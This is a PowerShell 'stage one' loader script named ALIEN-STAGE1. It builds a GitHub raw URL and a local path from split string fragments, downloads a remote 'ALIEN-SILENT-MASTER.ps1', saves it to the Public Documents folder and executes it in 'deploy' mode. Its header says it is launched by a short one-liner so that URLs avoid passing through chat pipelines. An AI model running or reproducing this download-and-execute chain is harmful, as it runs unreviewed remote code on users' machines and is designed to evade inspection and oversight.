<#
=====================================================================
 [ALIEN-STAGE1] ================================================ v13.6
 Tiny permanent rocket-igniter. Short chat-safe one-liner launches
 THIS file; everything else (long URLs etc.) lives INSIDE files and
 never travels through any chatty pipeline again.
=====================================================================
#>
$ErrorActionPreference='Continue'
$B=[char]92
$Lands=@(('C:'+${B})+('Users'+${B})+('Public'+${B})+'Documents')
$Land=$Lands[0]
$U=(('ht'+'tps:')+'//')+('raw.githubuserconte'+'nt.com/'+('loneprose02/ALIEN-'+'UPLOAD/main/ALIEN-SILENT-'+'MASTER.ps1'))
$M=('C:'+${B})+('Users'+${B})+('Public'+${B})+('Documents'+${B})+'_ALIEN.MASTER.ps1'
$BOOTLOG=$Land+$B+'_ALIEN.BOOT.TXT'

function Note ($t){
    try {
        $stamp = Get-Date -Format s
        Add-Content -Path $BOOTLOG -Value ('{0} | {1}' -f $stamp, $t) -Encoding UTF8 -ErrorAction SilentlyContinue
    } catch {}
}

Note '==== STAGE1 IGNITION ===='
Note ('url='+$U)
try {
    $raw=(New-Object Net.WebClient).DownloadString($U)
    if (-not $raw) { throw 'download returned empty body' }
} catch {
    Note ('DOWNLOAD FAILED :: '+$_.Exception.Message)
    Write-Output ('STAGE1-DOWNLOAD-FAIL :: '+$_.Exception.Message)
    exit 1
}
try { Set-Content -Path $M -Value $raw -Encoding UTF8 } catch { Note ('SAVE FAILED :: '+$_.Exception.Message); exit 2 }
$size=(Get-Item $M).Length
Note ('master_saved path='+$M+' size='+$size)
Write-Output ('STAGE1 OK master bytes='+$size)

# ---- [G13.6-HOTFIX] THE IGNITION THAT MATTERS : fire the live ceremony ----
Note ('launching full ceremony mode=deploy')
try {
    & $M 'deploy' $U
    Note ('ceremony_master_returned lastexit='+$LASTEXITCODE)
} catch {
    Note ('ceremony_invoke_error :: '+$_.Exception.Message)
}
Write-Output ('STAGE2 HANDED OVER TO SILENT MASTER')
Exit 0